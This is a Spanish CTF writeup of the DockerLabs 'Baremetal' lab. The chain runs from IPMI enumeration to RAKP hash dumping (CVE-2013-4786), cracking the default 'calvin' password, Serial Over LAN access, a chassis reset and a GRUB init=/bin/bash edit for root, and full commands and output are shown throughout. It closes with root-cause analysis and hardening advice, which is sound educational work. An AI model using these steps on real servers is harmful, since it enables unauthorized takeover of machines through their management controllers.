# DockerLabs · Baremetal — Writeup

> **Nota de elaboración:** esta máquina se resolvió y se documentó **con la ayuda de Claude** (asistente de IA de Anthropic). Claude guió la metodología paso a paso, ayudó a interpretar cada resultado y redactó este documento a partir de las capturas reales de la sesión. Todos los comandos se ejecutaron en la Kali del autor contra el laboratorio local de DockerLabs.

**Autor:** Roi Campos Parceiro
**Fecha:** 27/11/2026
**Plataforma:** DockerLabs
**Máquina víctima:** `172.17.0.2` (contenedor Docker)
**Máquina atacante:** Kali Linux 2026.2 (VirtualBox)

---

## Resumen

La única superficie visible por TCP es una web estática que habla de IPMI. Un escaneo UDP descubre un **BMC con IPMI 2.0 expuesto en 623/udp**. Aprovechando el diseño del intercambio RAKP de IPMI 2.0 (**CVE-2013-4786**) se obtiene el hash de la contraseña del usuario `ADMIN` sin autenticarse, y se rompe offline (`calvin`, la credencial por defecto histórica de Dell iDRAC). Con privilegios de administrador sobre el BMC se abre la consola serie por red (**Serial Over LAN**), se reinicia el servidor desde el BMC y, durante el arranque, se edita GRUB para añadir `init=/bin/bash`. El resultado es una consola de **root** sin pasar por el login del sistema.

**Cadena de ataque:**

```text
nmap TCP (80) → web con pistas IPMI → nmap UDP 623 (IPMI 2.0)
→ volcado de hash RAKP (CVE-2013-4786) → crackeo offline (ADMIN:calvin)
→ ipmitool como ADMINISTRATOR → SOL → chassis power reset
→ GRUB por SOL → init=/bin/bash → root
```

---

## 1. Despliegue del laboratorio

```console
┌──(kali㉿kali)-[~/Desktop/Baremetal]
└─$ sudo bash auto_deploy.sh baremetal.tar

                ##        .
          ## ## ##       ==
       ## ## ## ##      ===
   /""""""""""""""""\___/ ===
  {~~ ~~~~ ~~~ ~~~~ ~~ ~ /  ===- ~~~
   \______ o          __/
     \    \        __/
      \____\______/

  DOCKERLABS

Estamos desplegando la máquina vulnerable, espere un momento.

Máquina desplegada, su dirección IP es --> 172.17.0.2

Presiona Ctrl+C cuando termines con la máquina para eliminarla
```

![Despliegue correcto](capturas/00c_despliegue_ok.png)

La máquina queda desplegada en `172.17.0.2`. La terminal del script debe quedarse abierta: al pulsar Ctrl+C se elimina el contenedor.

Antes del despliegue se comprobó que Docker funcionaba y que no quedaban contenedores de trabajos anteriores:

```console
┌──(kali㉿kali)-[~/Desktop/Baremetal]
└─$ sudo docker ps -a
CONTAINER ID   IMAGE     COMMAND   CREATED   STATUS    PORTS     NAMES
```

> **Incidencia:** el primer intento falló con `open Baremetal.tar: no such file or directory` porque el fichero se llama `baremetal.tar` en minúscula, y Linux distingue mayúsculas de minúsculas. Ver el [Anexo A](#anexo-a-incidencias-del-entorno).

---

## 2. Reconocimiento

### 2.1 Conectividad y escaneo de puertos TCP

```console
┌──(kali㉿kali)-[~/Desktop/Baremetal]
└─$ ping -c 2 172.17.0.2
PING 172.17.0.2 (172.17.0.2) 56(84) bytes of data.
64 bytes from 172.17.0.2: icmp_seq=1 ttl=64 time=0.060 ms
64 bytes from 172.17.0.2: icmp_seq=2 ttl=64 time=0.076 ms

--- 172.17.0.2 ping statistics ---
2 packets transmitted, 2 received, 0% packet loss, time 1024ms
rtt min/avg/max/mdev = 0.060/0.068/0.076/0.008 ms

┌──(kali㉿kali)-[~/Desktop/Baremetal/scan]
└─$ sudo nmap -p- --open -sS -n -Pn --min-rate 5000 172.17.0.2 -oG allPorts
Starting Nmap 7.99 ( https://nmap.org ) at 2026-11-27 13:05 -0500
Nmap scan report for 172.17.0.2
Host is up (0.0000030s latency).
Not shown: 65534 closed tcp ports (reset)
PORT   STATE SERVICE
80/tcp open  http
MAC Address: CA:F2:1E:AF:DB:67 (Unknown)

Nmap done: 1 IP address (1 host up) scanned in 0.65 seconds
```

![Ping y nmap TCP](capturas/01_ping_nmap_allports.png)

- **TTL=64**: indica que probablemente es Linux. Es solo un indicio, porque el TTL se puede modificar.
- Solo hay un puerto TCP abierto: **80/tcp (HTTP)**.
- La MAC `CA:F2:1E:...` es la que genera Docker para el contenedor; no aporta información del fabricante.

### 2.2 Versiones y tecnologías

```console
┌──(kali㉿kali)-[~/Desktop/Baremetal/scan]
└─$ sudo nmap -sCV -p80 172.17.0.2 -oN targeted
Starting Nmap 7.99 ( https://nmap.org ) at 2026-11-27 13:06 -0500
Nmap scan report for 172.17.0.2
Host is up (0.000047s latency).

PORT   STATE SERVICE VERSION
80/tcp open  http    SimpleHTTPServer 0.6 (Python 3.11.2)
|_http-server-header: SimpleHTTP/0.6 Python/3.11.2
|_http-title: CTG \xC2\xB7 IPMI bajo exposici\xC3\xB3n
MAC Address: CA:F2:1E:AF:DB:67 (Unknown)

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 11.84 seconds

┌──(kali㉿kali)-[~/Desktop/Baremetal/scan]
└─$ whatweb http://172.17.0.2
http://172.17.0.2 [200 OK] Country[RESERVED][ZZ], HTML5, HTTPServer[SimpleHTTP/0.6 Python/3.11.2], IP[172.17.0.2], Python[3.11.2], Title[CTG · IPMI bajo exposición]
```

![nmap -sCV y whatweb](capturas/02_nmap_sCV_whatweb.png)

- Servidor: **SimpleHTTPServer 0.6 (Python 3.11.2)**. Solo sirve ficheros estáticos: no hay lenguaje del lado del servidor, formularios ni parámetros.
- Título: *"CTG · IPMI bajo exposición"*. Los `\xC2\xB7` y `\xC3\xB3n` del título en nmap son solo la codificación UTF-8 de `·` y `ón`.

### 2.3 Análisis de la web

![Portada de la web](capturas/03_web_portada.png)

El código fuente (`Ctrl+U`) no tiene comentarios ocultos, formularios ni rutas interesantes, pero el contenido es una guía clara de por dónde va la máquina:

- IPMI usa **UDP 623**.
- El **BMC** es un controlador independiente del sistema operativo.
- **SOL (Serial Over LAN)** transporta la consola serie por la red.
- Menciona explícitamente la **CVE-2013-4786** (autenticación RAKP de IPMI 2.0).
- Pista conceptual: IPMI es una vía de administración que existe *por debajo* del sistema operativo.

Fragmento relevante del código fuente:

```html
<div class="metric">UDP 623</div>
<div>Puerto habitual de IPMI sobre red.</div>
...
<strong>CVE-2013-4786</strong>. El problema está relacionado con el proceso de autenticación
<strong>RAKP</strong> de IPMI 2.0 ...
...
<strong>Pista conceptual:</strong>
piensa en IPMI como una vía de administración que existe
<em>por debajo</em> del sistema operativo.
```

> **Corrección del razonamiento:** en el paso 2.1 parecía que "solo hay un puerto abierto". En realidad solo se había escaneado **TCP**. Un `-sS` no dice nada de UDP, así que esa conclusión iba más allá de lo que permitían los datos. La web apunta precisamente a un servicio UDP.

---

## 3. Enumeración de IPMI (UDP 623)

```console
┌──(kali㉿kali)-[~/Desktop/Baremetal/scan]
└─$ sudo nmap -sU -p623 --script ipmi-version 172.17.0.2 -oN udp_ipmi
Starting Nmap 7.99 ( https://nmap.org ) at 2026-11-27 13:15 -0500
Nmap scan report for 172.17.0.2
Host is up (0.000076s latency).

PORT    STATE SERVICE
623/udp open  asf-rmcp
| ipmi-version:
|   Version:
|     IPMI-2.0
|   UserAuth: password, md5, md2, null
|   PassAuth: auth_msg, auth_user, non_null_user
|_  Level: 1.5, 2.0
MAC Address: CA:F2:1E:AF:DB:67 (Unknown)

Nmap done: 1 IP address (1 host up) scanned in 4.23 seconds
```

![nmap UDP 623](capturas/05_nmap_udp_623_ipmi.png)

| Campo | Valor | Interpretación |
|---|---|---|
| Puerto | 623/udp open (asf-rmcp) | BMC accesible desde la red |
| Versión | **IPMI-2.0** | Versión afectada por CVE-2013-4786 |
| UserAuth | password, md5, md2, **null** | Posible usuario nulo o anónimo (hipótesis por comprobar) |
| PassAuth | auth_msg, auth_user, non_null_user | Métodos de autenticación admitidos |

Se usa el script `ipmi-version` porque en UDP nmap a menudo no puede distinguir entre abierto y filtrado (`open|filtered`); que el servicio responda al script confirma que hay un BMC escuchando.

---

## 4. Explotación: volcado del hash RAKP (CVE-2013-4786)

### 4.1 Por qué funciona

En el intercambio **RAKP** de IPMI 2.0, el cliente envía un nombre de usuario y el BMC responde con un **HMAC-SHA1 calculado con la contraseña de ese usuario**, antes de que el cliente demuestre conocerla. Si el usuario existe, el atacante obtiene un valor que puede intentar romper **offline**, sin límite de intentos y sin generar logins fallidos en el BMC.

Es un fallo **de diseño del protocolo**, no de una implementación concreta, y por eso no hay parche. La mitigación consiste en no exponer el BMC y usar contraseñas robustas.

### 4.2 Volcado con Metasploit

```console
┌──(kali㉿kali)-[~/Desktop/Baremetal/scan]
└─$ msfconsole -q
msf > use auxiliary/scanner/ipmi/ipmi_dumphashes
msf auxiliary(scanner/ipmi/ipmi_dumphashes) > set RHOSTS 172.17.0.2
RHOSTS => 172.17.0.2
msf auxiliary(scanner/ipmi/ipmi_dumphashes) > set OUTPUT_HASHCAT_FILE /home/kali/Desktop/Baremetal/scan/ipmi_hashes.txt
OUTPUT_HASHCAT_FILE => /home/kali/Desktop/Baremetal/scan/ipmi_hashes.txt
msf auxiliary(scanner/ipmi/ipmi_dumphashes) > set OUTPUT_JOHN_FILE /home/kali/Desktop/Baremetal/scan/ipmi_hashes.john
OUTPUT_JOHN_FILE => /home/kali/Desktop/Baremetal/scan/ipmi_hashes.john
msf auxiliary(scanner/ipmi/ipmi_dumphashes) > run
[+] 172.17.0.2:623 - IPMI - Hash found: ADMIN:fa2cc615040400009226859a25a90a60aafc766567bb9832e97abe488f370d8123feae41d1e1626d7b9b84a3d1aa4a7ab6a2d4473cf0c912140541444d494e:efdcfa206907997f41944b0030ba00cfda16d66c
[+] 172.17.0.2:623 - IPMI - Hash for user 'ADMIN' matches password 'calvin'
[*] Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed
```

![Volcado de hashes con Metasploit](capturas/06_msf_ipmi_dumphashes.png)

- Se obtiene el hash del usuario **`ADMIN`**.
- El propio módulo lo rompe con su lista interna: **`ADMIN:calvin`**.
- El hash es distinto en cada ejecución porque incluye valores aleatorios (nonces) de la sesión, pero la contraseña que sale es siempre la misma. En la captura se ven dos ejecuciones con hashes diferentes y el mismo resultado.
- El final del hash, `41444d494e`, es simplemente `ADMIN` en hexadecimal: el nombre de usuario forma parte del material firmado.

### 4.3 Crackeo offline independiente con John the Ripper

Para demostrar el crackeo offline fuera de Metasploit:

```console
┌──(kali㉿kali)-[~/Desktop/Baremetal/scan]
└─$ john --format=rakp --wordlist=/usr/share/wordlists/rockyou.txt --pot=/tmp/baremetal.pot ipmi_hashes.john
Using default input encoding: UTF-8
Loaded 1 password hash (RAKP, IPMI 2.0 RAKP (RMCP+) [HMAC-SHA1 128/128 SSE2 4x])
Will run 2 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
calvin           (172.17.0.2 ADMIN)
1g 0:00:00:00 DONE (2026-11-27 13:37) 33.33g/s 1092Kp/s 1092Kc/s 1092KC/s 123456..eatme1
Use the "--show" option to display all of the cracked passwords reliably
Session completed.

┌──(kali㉿kali)-[~/Desktop/Baremetal/scan]
└─$ john --show --format=rakp --pot=/tmp/baremetal.pot ipmi_hashes.john
172.17.0.2 ADMIN:calvin

1 password hash cracked, 0 left
```

![Crackeo con john](capturas/07_john_crack_rakp.png)

La contraseña `calvin` sale en **0 segundos**, entre las primeras entradas de `rockyou.txt`.

> Se usó un potfile nuevo (`--pot=/tmp/baremetal.pot`) porque john ya tenía la contraseña guardada de una ejecución anterior y, sin él, no habría vuelto a crackear nada.

También se verificó con hashcat (modo 7300), quitando antes la IP que Metasploit añade delante del hash:

```console
┌──(kali㉿kali)-[~/Desktop/Baremetal/scan]
└─$ hashcat -m 7300 --username rakp.hash /usr/share/wordlists/rockyou.txt
...
fa2cc615040400009226859a25a90a60aafc766567bb9832e97abe488f370d8123feae41d1e1626d7b9b84a3d1aa4a7ab6a2d4473cf0c912140541444d494e:efdcfa206907997f41944b0030ba00cfda16d66c:calvin

Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 7300 (IPMI2 RAKP HMAC-SHA1)
Guess.Base.......: File (/usr/share/wordlists/rockyou.txt)
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
Progress.........: 2048/14344385 (0.01%)
```

Dos herramientas distintas llegan por separado a la misma contraseña, lo que confirma el resultado.

---

## 5. Acceso al BMC

```console
┌──(kali㉿kali)-[~/Desktop/Baremetal/scan]
└─$ ipmitool -I lanplus -H 172.17.0.2 -U ADMIN -P calvin mc info
Unable to Get Channel Cipher Suites
Device ID                 : 0
Device Revision           : 3
Firmware Revision         : 9.08
IPMI Version              : 2.0
Manufacturer ID           : 4753
Manufacturer Name         : MontaVista Software, Inc.
Product ID                : 3842 (0x0f02)
Product Name              : Unknown (0xF02)
Device Available          : yes
Provides Device SDRs      : no
Additional Device Support :
    Sensor Device
    SDR Repository Device
    SEL Device
    FRU Inventory Device
    IPMB Event Receiver
    Chassis Device
Aux Firmware Rev Info     :
    0x00
    0x00
    0x00
    0x00

┌──(kali㉿kali)-[~/Desktop/Baremetal/scan]
└─$ ipmitool -I lanplus -H 172.17.0.2 -U ADMIN -P calvin user list 1 | head -4
Unable to Get Channel Cipher Suites
ID  Name             Callin  Link Auth  IPMI Msg   Channel Priv Limit
1                    true    false      false      Unknown (0x00)
2   ADMIN            true    false      true       ADMINISTRATOR
3                    true    false      false      Unknown (0x00)
```

![mc info y user list](capturas/08_ipmitool_mc_info_user_list.png)

- **Las credenciales son válidas.** `ADMIN` tiene privilegio **ADMINISTRATOR** y mensajería IPMI habilitada, lo que supone control total del BMC.
- **ID 1, usuario sin nombre:** es el usuario nulo y explica el `null` del escaneo. Pero no tiene mensajería IPMI y su privilegio es `Unknown`, así que **la hipótesis del acceso anónimo queda descartada en la práctica**.
- **IDs 3 a 63:** vacíos (ver `capturas/08b_ipmitool_user_list_completa.png`); no hay más cuentas.
- **Fabricante:** MontaVista Software (ID 4753), es decir, **OpenIPMI**. El BMC está emulado (`ipmi_sim`), lo que es coherente con el aviso `Unable to Get Channel Cipher Suites`. En un servidor real aparecería Dell, HPE o Supermicro.
- El chasis admite control de energía (`Chassis Device`), algo que se usará más adelante.

---

## 6. Serial Over LAN

```console
┌──(kali㉿kali)-[~/Desktop/Baremetal/scan]
└─$ ipmitool -I lanplus -H 172.17.0.2 -U ADMIN -P calvin sol info 1
Unable to Get Channel Cipher Suites
Info: SOL parameter 'Authentication (2)' not supported
Info: SOL parameter 'Character Interval (3)' not supported
Info: SOL parameter 'Retry (4)' not supported
Info: SOL parameter 'Payload Channel (7)' not supported - defaulting to 0x01
Info: SOL parameter 'Payload Port (8)' not supported - defaulting to 623
Set in progress                 : set-complete
Enabled                         : true
Force Encryption                : false
Force Authentication            : false
Privilege Level                 : Unknown (0x00)
Character Accumulate Level (ms) : 0
Character Send Threshold        : 0
Retry Count                     : 0
Retry Interval (ms)             : 0
Volatile Bit Rate (kbps)        : IPMI-Over-Serial-Setting
Non-Volatile Bit Rate (kbps)    : IPMI-Over-Serial-Setting
Payload Channel                 : 1 (0x01)
Payload Port                    : 623

┌──(kali㉿kali)-[~/Desktop/Baremetal/scan]
└─$ ipmitool -I lanplus -H 172.17.0.2 -U ADMIN -P calvin sol activate
Unable to Get Channel Cipher Suites
[SOL Session operational.  Use ~? for help]
```

![sol info y sol activate](capturas/09_sol_info_activate.png)

- SOL **habilitado**, con `Force Encryption: false` y `Force Authentication: false`: el tráfico de la consola no va cifrado de forma obligatoria.
- La sesión SOL queda operativa. Para salir de ella se escribe `~.` al principio de una línea.

Al pulsar Enter aparece la consola del sistema operativo:

```console
Authentication required. Use the management controller to reboot this server.
ctg-server login:
```

![Login por SOL](capturas/10_sol_login_prompt.png)

**Tener la consola no equivale a tener una shell.** El sistema `ctg-server` pide login y no conocemos ninguna credencial suya. El propio mensaje indica el camino: reiniciar desde el controlador de gestión.

---

## 7. Escalada: reinicio desde el BMC y edición de GRUB

### 7.1 La idea

Con SOL más control de energía, el BMC da a un atacante remoto lo mismo que tendría alguien **delante del servidor con monitor y teclado**. Durante el arranque, antes de que exista el login del sistema, quien controla la consola puede intervenir en el gestor de arranque y cambiar cómo arranca el kernel. Es el principio clásico de que **acceso físico = acceso total**, con la diferencia de que aquí se consigue desde la red.

### 7.2 Reinicio del chasis

Con la sesión SOL abierta en una pestaña, desde otra:

```console
┌──(kali㉿kali)-[~/Desktop/Baremetal/scan]
└─$ ipmitool -I lanplus -H 172.17.0.2 -U ADMIN -P calvin chassis power status
Unable to Get Channel Cipher Suites
Chassis Power is on

┌──(kali㉿kali)-[~/Desktop/Baremetal/scan]
└─$ ipmitool -I lanplus -H 172.17.0.2 -U ADMIN -P calvin chassis power reset
Unable to Get Channel Cipher Suites
Chassis Power Control: Reset
```

![chassis power reset](capturas/11_chassis_power_reset.png)

> En un entorno real, `chassis power reset` es un **reinicio en caliente** sin avisar al sistema operativo: provoca caída del servicio, posible pérdida de datos y deja mucho rastro. En una auditoría real solo se haría con autorización explícita.

### 7.3 Menú de GRUB por SOL

En la pestaña del SOL:

```console
ctg-server login:
** CHASSIS RESET / POWER EVENT **

GNU GRUB 2.06
CTG enterprise server boot manager
──────────────────────────────────
* Debian GNU/Linux
  Memory test

Press 'e' to edit the selected entry, or 'c' for the GRUB command line.
```

![Menú GRUB](capturas/12_sol_grub_menu.png)

El reinicio llega al servidor (`** CHASSIS RESET / POWER EVENT **`) y por SOL aparece **GNU GRUB 2.06**. Desde ahí se puede editar la entrada (`e`) o abrir la línea de comandos de GRUB (`c`).

### 7.4 Edición de los parámetros del kernel

```console
e
GNU GRUB editing mode
linux /vmlinuz-6.1-ctg root=/dev/vda1 ro quiet

Edit the linux line, append init=/bin/bash, then enter 'boot'.
linux>
```

![Modo edición de GRUB](capturas/13_grub_edit_mode.png)

Significado de la línea original:

| Parámetro | Función |
|---|---|
| `/vmlinuz-6.1-ctg` | Kernel que se carga |
| `root=/dev/vda1` | Partición donde está el sistema |
| `ro` | Monta la raíz en solo lectura |
| `quiet` | Arranque sin mensajes |

El objetivo es añadir **`init=/bin/bash`**: en lugar de arrancar el sistema normal (systemd → servicios → login), el kernel ejecuta una shell como primer proceso (PID 1), con privilegios de root y sin pedir contraseña.

Primer intento, fallido:

```console
linux> linux /vmlinuz-6.1-ctg root=/dev/vda1 ro quiet

[grub] kernel line accepted. Add init=/bin/bash.
linux> init=/bin/bash

[grub] Use: linux /vmlinuz-6.1-ctg root=/dev/vda1 rw init=/bin/bash
boot

[grub] no privileged kernel override configured.
boot>
```

![Intento con ro](capturas/14_grub_intento_ro.png)

- La consola procesa **cada línea por separado**, así que escribir la línea del kernel y `init=/bin/bash` en entradas distintas no sirve.
- El editor exige el formato `linux /vmlinuz-6.1-ctg root=/dev/vda1 rw init=/bin/bash`. Con `rw` el sistema de ficheros raíz se monta en lectura y escritura; con `ro` se tendría shell pero no se podría modificar nada.

Línea correcta, escrita en una sola entrada:

```console
linux /vmlinuz-6.1-ctg root=/dev/vda1 rw init=/bin/bash

[grub] kernel line modified: init=/bin/bash
Type 'boot' to continue.
boot> boot

Booting with modified kernel arguments...
[    0.000000] CTG kernel: emergency lab console

You are in the initramfs-style root console.
Try: id | whoami | cat /root/flag.txt | help
root@(initramfs):/#
```

![Consola root](capturas/15_grub_init_bash_root_console.png)

---

## 8. Root y flag

```console
root@(initramfs):/# id
uid=0(root) gid=0(root) groups=0(root)
root@(initramfs):/# whoami
root
root@(initramfs):/# cat /root/flag.txt
Congratulations!
root@(initramfs):/#
```

![id, whoami y flag](capturas/16_root_id_flag.png)

**Máquina comprometida como root.**

> **Precisión:** la consola final es una *"initramfs-style root console"* emulada por el laboratorio, no un Debian real arrancado con `init=/bin/bash`. La técnica sí es real y funciona así en servidores físicos; en este escenario la ejecución está simulada.

---

## 9. Análisis de la causa raíz

Ninguna vulnerabilidad por sí sola explica el compromiso. Es la **combinación** de varias:

1. **BMC accesible desde la red** de la máquina atacante, en lugar de estar en una red de gestión aislada.
2. **IPMI 2.0 con RAKP**, que entrega a cualquiera el material para crackear la contraseña de un usuario válido (CVE-2013-4786).
3. **Credencial por defecto o trivial** (`calvin`), que cae al instante con un diccionario.
4. **SOL habilitado** sin cifrado ni autenticación forzados.
5. **GRUB sin contraseña**, que permite editar los parámetros del kernel desde la consola.

Con una contraseña robusta en el BMC, el punto 2 seguiría existiendo, pero el hash sería en la práctica imposible de romper. Con GRUB protegido, el acceso al BMC no se habría traducido directamente en root.

---

## 10. Recomendaciones

| Prioridad | Medida |
|---|---|
| Alta | Aislar las interfaces BMC en una **VLAN o red de gestión dedicada** con acceso restringido, nunca alcanzable desde redes de usuarios. |
| Alta | **Cambiar las credenciales por defecto** del BMC y usar contraseñas largas y únicas por equipo. Es la única defensa real frente al crackeo offline del hash RAKP. |
| Alta | **Deshabilitar IPMI sobre LAN** si no se usa, o restringirlo por ACL o firewall. |
| Media | Desactivar el **usuario nulo o anónimo** y el **cipher 0**. |
| Media | En SOL, **forzar cifrado y autenticación** y limitarlo a las cuentas necesarias. |
| Media | **Proteger GRUB con contraseña** (`password_pbkdf2`) para impedir la edición de parámetros del kernel. Valorar Secure Boot y cifrado de disco. |
| Media | **Actualizar el firmware** del BMC. |
| Baja | **Monitorizar** el registro de eventos del BMC (SEL) y alertar ante reinicios no planificados o inicios de sesión IPMI. |

---

## Anexo A: incidencias del entorno

| Problema | Causa | Solución |
|---|---|---|
| `open Baremetal.tar: no such file or directory` | El fichero es `baremetal.tar`; Linux distingue mayúsculas de minúsculas | Usar el nombre correcto (y el autocompletado con Tab) |
| `zsh: bad pattern: ^[[200~sudo` | Códigos de *bracketed paste* al pegar desde el portapapeles de VirtualBox | Escribir a mano o ejecutar `unset zle_bracketed_paste` |
| `rockyou.txt: No such file or directory` | En Kali viene comprimido | `sudo gunzip /usr/share/wordlists/rockyou.txt.gz` |
| hashcat: `No OpenCL ... platform found` | La VM no tiene runtime OpenCL | `sudo apt install pocl-opencl-icd`, o usar john |
| hashcat: `Token length exception` | El fichero de Metasploit lleva la IP delante del hash | Quitar la IP; `-m 7300 --username` |
| `ipmitool: command not found` | No viene instalado por defecto | `sudo apt install ipmitool` |

Primer intento de despliegue:

```console
┌──(kali㉿kali)-[~/Desktop/Baremetal]
└─$ ^[[200~sudo bash auto_deploy.sh Baremetal.tar~
zsh: bad pattern: ^[[200~sudo

┌──(kali㉿kali)-[~/Desktop/Baremetal]
└─$ sudo bash auto_deploy.sh Baremetal.tar
[sudo] password for kali:
...
Estamos desplegando la máquina vulnerable, espere un momento.
open Baremetal.tar: no such file or directory

Ha ocurrido un error al cargar el laboratorio en Docker.
```

![Error de despliegue](capturas/00a_error_despliegue_mayusculas.png)

Estado de Docker durante la comprobación:

```console
┌──(kali㉿kali)-[~/Desktop/Baremetal]
└─$ sudo systemctl status docker
● docker.service - Docker Application Container Engine
     Loaded: loaded (/usr/lib/systemd/system/docker.service; enabled; preset: enabled)
     Active: active (running) since Fri 2026-11-27 12:29:40 EST; 3min 52s ago
...
Nov 27 12:29:40 kali systemd[1]: Started docker.service - Docker Application Container Engine.
```

![Estado de Docker](capturas/00b_docker_status.png)

---

## Referencias

- CVE-2013-4786: IPMI 2.0 RAKP authentication (NVD).
- Metasploit: módulo `auxiliary/scanner/ipmi/ipmi_dumphashes`.
- hashcat: modo 7300 (IPMI2 RAKP HMAC-SHA1). John the Ripper: formato `rakp`.
- Documentación de `ipmitool` (`sol`, `chassis`, `user`, `mc`).
